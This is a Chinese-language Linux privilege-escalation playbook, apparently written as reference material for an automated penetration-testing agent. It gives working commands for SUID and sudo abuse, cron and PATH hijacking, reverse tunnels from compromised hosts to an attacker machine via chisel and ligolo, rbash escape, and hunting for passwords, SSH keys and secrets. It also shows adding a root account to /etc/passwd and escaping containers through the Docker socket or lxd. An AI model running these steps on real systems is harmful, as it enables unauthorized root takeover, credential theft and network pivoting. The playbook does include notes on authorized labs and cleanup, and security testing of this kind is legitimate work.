# Linux 本地提权参考手册 (Linux Privilege Escalation Playbooks)
> 维护说明：本手册为 Aegis 通用战术参考，命令以本机 Kali 工具链实测为准；修改请同步 SKILL.md 索引与 docs/designs/60-常规渗透测试技能缺漏审计与参考库补全方案.md。

---

## SUID 特权二进制排查与利用 (SUID Enumeration) <a id="suid-enumeration"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 已获取低权限交互式或非交互式命令执行 Shell（如 `www-data`、普通低权限用户）；
- 系统中存在带有 `4000` 权限位、属主为 `root` 的可执行文件。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 一键全盘排查 SUID 二进制（带数字属主）与当前不可读目录清单（交叉锁定下一跳钥匙）
find / -xdev -perm -4000 -type f -printf '%m %U:%G %p\n' 2>/dev/null | sort -k2
find / -xdev -type d ! -readable -printf '%m %U:%G %p\n' 2>/dev/null

# 2. 重点比对自定义路径（如 /home/*、/opt/*、/usr/local/bin/*）或非常规可执行文件
# 检查该二进制文件数字属主与动态链接（勿仅信 ls 用户名字符串）
file <BINARY_PATH>
stat -c '%a %u:%g %n' <BINARY_PATH>
ldd <BINARY_PATH> 2>/dev/null

# 3. 对照 GTFOBins 判定是否为已知特权逃逸工具；若为自定义程序，排查外部命令与可写配置监听原语：
strings -a -n 4 <BINARY_PATH> | grep -Ei "system|exec|popen|\.cfg|\.conf|\.ini|port|bind|listen"
# 若同目录存在可写 .cfg/.conf（如 666/组可写），检查能否修改监听地址/端口后直接以 SUID 属主身份拉起可控实例：
stat -c '%a %u:%g %n' "$(dirname <BINARY_PATH>)"/*.cfg "$(dirname <BINARY_PATH>)"/*.conf 2>/dev/null
```

### 3. 验证判据 (Oracle)
- 执行提权动作后，`id` 命令回显中包含 `euid=0(root)` 或 `uid=0(root)`。

### 4. 注意事项与限制
- 优先选择安全只读提权方式（如 `cat /etc/shadow` 或派生 root subshell），避免破坏已有系统环境。

---

## Sudo 错配与免密指令审计 (Sudo Misconfiguration) <a id="sudo-misconfig"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 评估当前低权用户是否被赋予了部分命令的免密 sudo 特权。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 非交互式列出当前用户拥有的 sudo 特权 (不触发密码等待)
sudo -l -n 2>/dev/null

# 2. 检查被授权目标绝对路径及父目录权限（目标脚本可写，或目标尚不存在但父目录对当前用户可写）
ls -ld <TARGET_DIR> <TARGET_PATH> 2>/dev/null
```
- **root 直接可写/待建目标路径**：若目标文件可写、或目标文件尚不存在但父目录对当前用户可写，直接写入可执行提权脚本（`#!/bin/sh` + 赋予权限/读目标/弹 shell，`chmod +x`），再以 `sudo <TARGET_PATH>` 触发执行。
- **非 root 中转用户文件权限滥用**：当 `sudo -l` 显示 `(other_user) NOPASSWD: /bin/cp` 等文件复制/写入命令且本地开放 SSH 时，在 `/tmp` 生成临时密钥对，用该 `sudo -u <other_user>` 权限将公钥写入对方 `~/.ssh/authorized_keys`（并保持 `600` 权限），随后以 `other_user` 登录并**立即重跑 `sudo -l -n` 与 SUID 排查**。
- **sudoers DENY 精确匹配绕过**：`!command arg1 arg2` 是对完整命令行做**精确字符串匹配**，追加一个额外参数（甚至空参数 `""`）即变成另一条命令，可绕过 DENY 但仍命中更宽的 allow 规则；
- **wrapper 子串黑名单漏同义 flag**：sudo 授权指向 wrapper 且用子串/黑名单过滤危险参数时，改用未拉黑的同义写法（如 `find -execdir`、`tar --to-command`、`git -c alias.x=...`），先枚举该二进制完整 flag 命名空间再挑；
- **标准二进制作业**：其余系统二进制对照 GTFOBins 查看对应 `sudo` 利用参数。

### 3. 验证判据 (Oracle)
- 成功利用 sudo 执行特权操作，回显 `root` 权限内容。

### 4. 注意事项与限制
- `sudo -l -n` 只反映当前会话的非交互免密授权矩阵：无回显或仅列出部分命令时，不代表该用户完全没有 sudo 面，须结合 `ls -ld <TARGET_DIR> <TARGET_PATH>` 的属主/权限复核，不能只看命令名就下结论；
- `sudo -l` 自身被口令挡住或无回显时，可直读 `/etc/sudoers`、`/etc/sudoers.d/*`、`/etc/doas.conf`（**若可读**）；使用 doas 的发行版属同一攻击面，按 `doas.conf` 语法复核授权矩阵；
- 写入/待建目标脚本必须以 `#!/bin/sh` 开头并用 `chmod +x` 赋予可执行位，触发方式固定为 `sudo <TARGET_PATH>`；提权写入只落在 `sudo -l` 授权目标上，不得改写成系统已有二进制或其他系统文件；
- 走非 root 中转用户时，`authorized_keys` 只追加公钥、权限保持 `600`，不得覆盖对方已有条目；以 `other_user` 登录后必须**立即重跑 `sudo -l -n` 与 SUID 排查**，不能停在中转账户；
- 标准二进制只能按 GTFOBins 对应 `sudo` 用法执行，不得盲试参数；是否成功一律以 §3 的 root 回显为准，命令无报错不等于提权成功；
- 目标文件/父目录不可写且无 GTFOBins 匹配时，如实记录「sudo 规则存在但当前路径不可利用」，不得强改系统文件；新增脚本、`authorized_keys` 条目与临时密钥对需登记并在收尾时清理。

---

## 计划任务与本地监听服务 (Cron & Local Services) <a id="cron-and-local-ports"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- SUID 与 Sudo 无明显漏洞时，排查本地后台常驻的定时作业与私有通信端口。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 审计系统全局 Crontab 与用户 Cron
cat /etc/crontab 2>/dev/null
ls -la /etc/cron.* 2>/dev/null

# 2. 查看仅对 127.0.0.1 开放的内部监听端口
ss -tlpn 2>/dev/null || netstat -tlpn 2>/dev/null

# 3. 检查是否有 root 权限运行的自定义脚本对普通用户可写
find /etc/cron* -writable 2>/dev/null
```

### 3. 验证判据 (Oracle)
- 发现属主为 root 但包含可写脚本的定时任务只是**候选**：须实证该任务确以 root 执行并取得 `euid=0(root)`（或属主 `4755 root` 的落地文件，如 `/tmp/rootbash`），且 syslog 显示该 tick 执行成功，才算提权成立；
- 发现仅监听本地的未鉴权管理服务，也须实际取到服务数据/管理回显，仅“有监听”不算结论。

### 4. 注意事项与限制
- **严格排查 PATH 劫持真实性**：即使低权用户（如 `staff` 组）对 `/usr/local/bin` 等前序 PATH 目录具备写权限，也必须先实证证明“是否存在 root 计划任务正在调用未加绝对路径限定的同名外部命令”。严禁仅凭“目录可写且 PATH 排前”就凭空臆想计划任务必然会触发劫持；
- **禁止等待超长时延周期**：若某个定时任务的触发周期为天级（如 `cron.daily` 设在次日 06:25）或周级，且系统不存在 `anacron` 或任何受控手动触发路径，严禁将提权判定押宝于长时间死等轮询，必须判定该方向在当前评估周期内不具备可行性，立即收敛并回退至本地 SUID 二进制或应用漏洞攻坚；
- **防范 Dash 权限自降陷阱**：Debian/Ubuntu 等发行版中 `/bin/sh` 默认软链至 `dash`。当以普通用户启动属主为 root 的 SUID dash 副本时，若未指定保留特权参数（老版本 dash 不支持 `-p`），shell 将在初始化瞬间主动将 `euid` 降回实际 `uid`，导致简单的 `cp /bin/sh /tmp/rootsh; chmod 4755` 提权 PoC 失效。
- **符号链接翻转须保证原子语义**：`ln -sf` 不带 `-T` 在目标已存在/为目录时不会严格覆盖，竞态窗口会塌陷；翻转必须用 `ln -sfT` 或 `unlink && ln -s`；
- **警惕 wrapper copy-then-check 竞态转移**：若包装脚本为 `cp <script> /tmp/.cache.$$ ; md5sum ; bash` 模式，竞态点转移到 copy 步骤，需在 copy 与校验之间替换符号链接；
- **sha256 并非更安全**：`sha256sum -c` 的 CPU 开销比 md5 更大，校验与执行两次 open 之间的窗口反而**更宽**，不要因“sha256 更强”放弃该方向。

---

## 本地端口转发与两层跳板隧道 (Tunneling & Pivoting) <a id="tunneling-pivoting"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- **回环服务三级取用优先级**（按成本从低到高）：① **靶机已有 Shell 直接内连**（如 `nc 127.0.0.1 <PORT>`、`ssh -p <PORT> user@127.0.0.1`）> ② **靶机侧中继转发**（`setsid socat ... </dev/null >/tmp/fw.log 2>&1 &`）> ③ **`ssh -L/-R` 隧道**；
- **两层攻防拓扑时序**：先突破第一层靶机获得普通 Shell ➔ 本地枚举（`ss -tlpn`）发现私有服务仅监听在内部 `127.0.0.1:INTERNAL_PORT` ➔ 选用上述最低成本通路访问 ➔ 针对目标端口启动第二层漏洞分析；

### 2. 标准排查作业流 (SOP)
```bash
# 1. SSH 本地端口转发 (-L): 将远程 127.0.0.1:REMOTE_PORT 映射到本地 LOCAL_PORT
# 攻击机执行（推荐），避免在靶机上残留监听进程：
ssh -L LOCAL_PORT:127.0.0.1:REMOTE_PORT user@TARGET_IP -N -f

# 2. Socat 单向/双向端口转发 (在已拿下的靶机上执行，无需 SSH 认证):
# 远端监听转发：将靶机内部 127.0.0.1:TARGET_PORT 暴露给外部攻击机访问
socat TCP-LISTEN:EXPOSED_PORT,fork TCP:127.0.0.1:TARGET_PORT &

# 3. 验证本地/暴露端口连通性
nc -zv 127.0.0.1 LOCAL_PORT

# 4. chisel：反向 SOCKS5（目标可出网、只需上传单个静态二进制）
# 攻击机：起服务端并允许反向隧道
chisel server -p 8080 --reverse --socks5 -v
# 靶机侧（上传对应架构的 chisel 后执行）：
./chisel client <ATTACKER_IP>:8080 R:socks
# 攻击机本地 1080 即为 SOCKS5（proxychains4 默认指向 127.0.0.1:1080）
proxychains4 -q curl -s -m 8 http://127.0.0.1:INTERNAL_PORT/
proxychains4 -q nmap -sT -Pn -n -p INTERNAL_PORT <INTERNAL_CIDR> --open

# 5. chisel：单端口反向转发（比 SOCKS 更轻，适合只打一个服务）
# 靶机侧：./chisel client <ATTACKER_IP>:8080 R:9000:127.0.0.1:INTERNAL_PORT
# 之后攻击机直接访问 127.0.0.1:9000

# 6. ligolo-ng：多网段/全协议首选（需要一个 tun 设备，攻击机需 root）
sudo ip tuntap add user "$(whoami)" mode tun ligolo && sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601
# 靶机侧：./ligolo-agent -connect <ATTACKER_IP>:11601 -ignore-cert
# proxy 交互中依次执行：session → ifconfig → start
sudo ip route add <INTERNAL_CIDR> dev ligolo        # 加回程路由后可直接 nmap/curl 内网

# 7. 无 chisel/ligolo 时的兜底：SSH 动态转发 + SOCKS5
ssh -D 1080 -N -f -o StrictHostKeyChecking=no user@TARGET_IP
proxychains4 -q curl -s -m 8 http://127.0.0.1:INTERNAL_PORT/
# 注意：proxychains 下 nmap 必须用 -sT（全连接），-sS 原始包无法走代理
proxychains4 -q nmap -sT -Pn -n -p INTERNAL_PORT <INTERNAL_CIDR> --open

# 8. 反向隧道（目标出网受限、只能回连攻击机时）
ssh -R 9000:127.0.0.1:INTERNAL_PORT -N -f user@TARGET_IP
# 之后在靶机侧 127.0.0.1:9000 即攻击机侧的 9000 端口，可用于回连或二级跳板

# 9. 每增加一层跳板，重新验证：代理链是否存活、DNS 是否泄漏、原始入口是否仍可用
```

### 3. 验证判据 (Oracle)
- **最低成本通路**：`nc -zv 127.0.0.1 LOCAL_PORT` 回显 `succeeded`/`open`（第 3 步），且 `nc 127.0.0.1 <PORT>` 取到的 banner 与 `ss -tlpn` 中该内部端口的服务标识一致；
- **socat 中继**：从攻击机 `nc <TARGET_IP> EXPOSED_PORT` 回显与靶机内连 `127.0.0.1:TARGET_PORT` 完全一致（同 banner/同协议应答），才算通路成立；
- **chisel / ssh -D SOCKS**：`proxychains4 -q curl -s -m 8 http://127.0.0.1:INTERNAL_PORT/` 返回内部服务的真实响应体（而非连接超时/拒绝），`proxychains4 -q nmap -sT -Pn -n -p INTERNAL_PORT <INTERNAL_CIDR> --open` 命中目标端口；
- **ligolo-ng**：proxy 交互中 `session` 列到 agent、`start` 后 `ip route` 含新加的回程路由，且能直接 `curl`/`nmap` 内网而不依赖 proxychains；
- **单端口反向转发（第 5/8 步）**：攻击机 `127.0.0.1:9000` 上的服务指纹与远端 `INTERNAL_PORT` 一致；
- **多级跳板（第 9 步）**：每层都需复验代理链存活、DNS 不泄漏、原始入口仍可用；隧道通但服务无应答时，只能判定“通路建立”，不得据此断定目标服务不存在或已下线。

### 4. 注意事项与限制
- 严守三级取用优先级（靶机内连 > 靶机侧 socat 中继 > `ssh -L/-R` 隧道），能用最低成本通路就不要引入额外代理层；
- 分清方向再动手：`-L` 在攻击机侧监听（推荐、无靶机残留），`-R` 用于目标出网受限的反向回连；方向搞反的典型症状是“端口开着但无任何应答”；
- `R:socks` 依赖服务端 `--socks5`：去掉该 flag 后客户端仍能连上但拿不到 SOCKS 代理（`proxychains` 全超时），不得误改回 `-v`；
- `ssh -L` 支持三段式 `LOCAL:host:port`（经跳板访问第三方主机），仅写 `LOCAL:PORT` 时默认连靶机自身 `127.0.0.1`；
- 靶机侧 `socat`/`chisel`/`ligolo-agent` 必须后台化（`setsid ... </dev/null >/tmp/fw.log 2>&1 &`）并记录 PID，收尾统一清理；上传的静态二进制、`ip tuntap`/`ip route` 变更同样需要登记与回滚；
- `proxychains` 下 `nmap` 必须用 `-sT`，`-sS` 原始包无法走代理（第 7 步注释），否则得到全量虚假 filtered；
- `ligolo-ng` 依赖 tun 设备与攻击机 root，无此条件时退回 chisel 或 `ssh -D`；
- SOCKS 只代理 TCP，UDP/ICMP 探测拿不到结果，不能据此否定内部主机存在；
- 端口映射仅是通路而非漏洞；只对已确认的目标端口做验证（`-p` 精确端口），不得借隧道对内部网段做超范围全端口扫描。

---

## 受限 Shell 逃逸与凭据猎杀 (Restricted Shell & Credential Hunt) <a id="rbash-credentials"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 登录后被限制在 `rbash` 等沙箱中，缺乏常用解释器或无法更改目录/PATH；
- 需进一步提权或横向移动，猎杀本地配置文件与环境变量中的明文密钥。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 免交互口令/密钥 SSH 直连并绕过 rbash (由 sshd 直接拉起 /bin/bash 或单次执行命令)
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -p <PORT> <USER>@<TARGET_IP> -t "/bin/bash"
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -p <PORT> <USER>@<TARGET_IP> "id; sudo -l -n"
sshpass -p '<PASS>' scp -o StrictHostKeyChecking=no -P <PORT> <USER>@<TARGET_IP>:/path/to/file .
# scp/SFTP 由 sshd 侧处理，不受 rbash 的 cat/PATH 限制，可直接取回被禁读文件（前提：sshd 开启 sftp/scp）
# 若已写入己方临时公钥至 ~/.ssh/authorized_keys，后续直接 ssh -i <KEY_PATH> 复用会话

# 2. 定向扫描敏感凭据与配置文件
find / -name ".env" -o -name "*.conf" -o -name "*.ini" -o -name "config*.php" 2>/dev/null
find /home -name ".bash_history" -exec cat {} + 2>/dev/null

# 3. SSH 密钥闭环与备份副本比对（发现 authorized_keys 或 .backup/.old/*.bak 时必做）
find / -xdev \( -name 'authorized_keys' -o -name '*.pub' \) 2>/dev/null | xargs -r -n1 ssh-keygen -lf 2>/dev/null
find / -xdev \( -name 'id_*' ! -name '*.pub' -o -name '*.pem' \) 2>/dev/null | while read k; do
  p=$(ssh-keygen -y -f "$k" 2>/dev/null) && echo "$k => ${p:0:60}..."
done
# 若同用户存在多份私钥副本（如 ~/.ssh/id_rsa 与 ~/.backup/.ssh/id_rsa），务必 diff 确认差异

# 4. 账号表数字审计（防同名诱饵与空白字符用户名）与环境变量/特权能力位
grep -nE '^[^:]*[[:space:]]+:' /etc/passwd 2>/dev/null
awk -F: '$3==0 || $3>=1000 {printf "[%s] uid=%s gid=%s home=%s\n",$1,$3,$4,$6}' /etc/passwd
env
getcap -r / 2>/dev/null
```

### 3. 验证判据 (Oracle)
- **rbash 逃逸**：`ssh -t "/bin/bash"` 或单次远端命令（第 1 步）返回正常回显，而非 `rbash: xxx: restricted`；进入后 `echo $0` / `cd /` / 设置 `PATH` 均不再被拒绝，即证明已落到非受限 bash（由 sshd 直接拉起，不经过登录 shell 的 rbash 初始化）；
- **凭据有效性**：`sshpass -p '<PASS>' ssh ... "id"` 回显目标用户 `uid/gid`，才算口令确实可用；`ssh-keygen -y -f <KEY>` 能导出公钥（且写入 `authorized_keys` 后 `ssh -i <KEY>` 免密登录成功），才算私钥可用；`ssh-keygen -lf` 对 `.pub`/`authorized_keys` 输出的指纹即该主机受信密钥清单；
- **私钥副本已比对**：同一用户的多份私钥（`id_rsa` 与 `.backup/.ssh/id_rsa`）已 `diff`，差异结论明确（不同即存在两把可用钥匙）；
- **账号表审计收敛**：`awk` 输出中 uid=0 的非 root 行、或 `grep -nE '^[^:]*[[:space:]]+:'` 命中的空白字符用户名，必须再用 `/etc/shadow` 可读性或实际登录验证，才能判定为可用后门账号；
- **能力位**：`getcap -r /` 命中的二进制需能实际越过原权限（读到原本 `Permission denied` 的文件或切换 `uid`），仅“有 cap 标记”不算结论。

### 4. 注意事项与限制
- rbash 限制的是登录 shell 的内建与 `PATH`，不必然阻断 sshd 执行命令：`-t "/bin/bash"` 与单次远端命令是首选，但若服务端配置了 `ForceCommand`/`PermitTTY no`，该通路可能仍被拦，应如实记录为“逃逸受阻待复测”而非断言无解；
- 端口转发不绕过 MAC：SELinux/AppArmor 在内核层对所有 ssh 派生进程生效，除 `ForceCommand`/`PermitTTY no` 外还须看 `getenforce`/`aa-status`，转发通但取不到文件时按 MAC 排查而非断言无解；
- `sshpass` 会把口令暴露在进程表与命令行中，仅限授权靶场使用；一旦公钥写入成功，后续一律改用 `ssh -i <KEY_PATH>` 复用会话，避免重复暴露口令；
- 凭据猎杀全程只读：除按授权写入 `~/.ssh/authorized_keys` 外，不得修改目标 `.bash_history`、`.env`、`config*.php` 等文件；新增的 `authorized_keys` 条目、临时密钥对必须登记并在收尾时清理；
- `find /` 在受限环境下会因权限大量静默失败（`2>/dev/null`），输出为空 **不等于** 无凭据，需换到家目录、`/var/www`、`/opt` 等可读范围复核；
- 同名诱饵账号与空白字符用户名是常见陷阱，profile 行本身不足以定性，须以认证结果为准；
- `scp` 取回的私钥/配置属于敏感样本，必须落在本次运行 `work/` 目录，禁止散落到宿主机 `/tmp`。

---

## Capabilities 滥用与容器逃逸 (Capabilities & Container Escape) <a id="capabilities-container"></a>
`[ExpeL Confidence: 2 | Hits: 1]`

### 1. 适用场景
- 已拿到低权 Shell，但 `sudo -l` 为空、SUID 无自定义项；或发现当前处于容器内（`/.dockerenv`、cgroup 含 `docker`/`kubepods`）；
- 需要判断「是否有宿主级资源可直接借用」。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 容器判定与环境泄露（任何一个命中即视为容器）
ls -la /.dockerenv 2>/dev/null
cat /proc/1/cgroup 2>/dev/null | head -5
grep -E 'docker|kube|containerd' /proc/self/mountinfo 2>/dev/null | head -5
env | grep -Ei 'pass|secret|token|key|host|url|dsn|ssh' | head -20
cat /proc/1/environ 2>/dev/null | tr '\0' '\n' | grep -Ei 'pass|secret|token|key' | head

# 2) 文件能力位（比 SUID 更隐蔽，常被漏查）
getcap -r / 2>/dev/null
capsh --print 2>/dev/null | head -20

# 3) 高价值能力对应的最小验证（只读优先）
# cap_dac_read_search：绕过读权限检查（读 shadow / 私钥）
getcap -r / 2>/dev/null | grep -E 'cap_dac_read_search|cap_dac_override'
# 命中后例如：<BIN> -c 'cat /etc/shadow' 或 tar 打包后取回
# cap_setuid / cap_setgid：直接切 UID
# 命中后例如：<BIN> -c 'import os; os.setuid(0); os.system("id")'
# cap_dac_override：绕过写权限检查（追加 root 用户；注意 shadow 同步风险）
# 命中后例如：<BIN> -c 'open("/etc/passwd","a").write("pwned::0:0::/root:/bin/bash\n")'
# 追加 passwd 后常需同步 /etc/shadow 条目（或改用 chpasswd），否则登录校验失败；操作前先备份两份文件
# cap_sys_admin：挂载/命名空间能力，结合容器逃逸使用

# 4) Docker socket（容器内或宿主低权均可遇到）
ls -la /var/run/docker.sock 2>/dev/null
curl -s --unix-socket /var/run/docker.sock http://localhost/version | head -c 300
# 可写时（授权且允许）：
# docker -H unix:///var/run/docker.sock run --rm -v /:/hostfs alpine chroot /hostfs id

# 5) privileged 容器 / 宿主目录可写挂载
mount | grep -E ' / |/host|/mnt' | head -10
# 若 /dev/sdX 已挂入且可写：用宿主二进制做 SUID 提权（切勿用容器内二进制）
# 例：cp /bin/bash /mnt/host_tmp/bash_suid && chmod u+s /mnt/host_tmp/bash_suid

# 6) lxd/lxc 组
id | grep -q lxd && echo "[+] lxd group" 
lxc image list 2>/dev/null | head
# 授权允许时的通用路径：lxc init 镜像 → security.privileged=true → 挂载 / 到容器 → 读写宿主
```

### 3. 验证判据 (Oracle)
- 能力位：`getcap` 输出中含目标能力，且用该二进制成功读到原本 `Permission denied` 的文件；
- Docker socket：`/version` 返回 JSON 且能列容器；
- 容器逃逸：在宿主路径执行 `id` 返回宿主 root（或读到宿主 `/etc/shadow`）。

### 4. 注意事项与限制
- 先只读（列目录/读文件），再谈写入；写入的 SUID 二进制必须记录路径并清理；
- 改 `/etc/passwd` 追加 root 用户后常需同步 `/etc/shadow` 条目（或直接 `chpasswd`），只改 passwd 往往登录校验失败甚至锁死账号；操作前先备份两份文件；
- user-namespace / OverlayFS copy-up 后 `cap_setuid` 未必保留（如 GameOver(lay) 修复后），失败时应快速改用 `cap_dac_read_search` 读目标文件，不要死磕 setuid；
- `cap_net_raw` 需有实际流量才可嗅探，无业务流量时不得据此判「无凭据」；
- cgroup v2 + 内核 ≥5.8 时 `release_agent` 逃逸通常失效，不要死磕；
- 容器内 `root`（uid=0）不等于宿主 root，结论必须写明「容器内/宿主」；
- 逃逸动作风险极高，仅在授权且明确允许时执行。
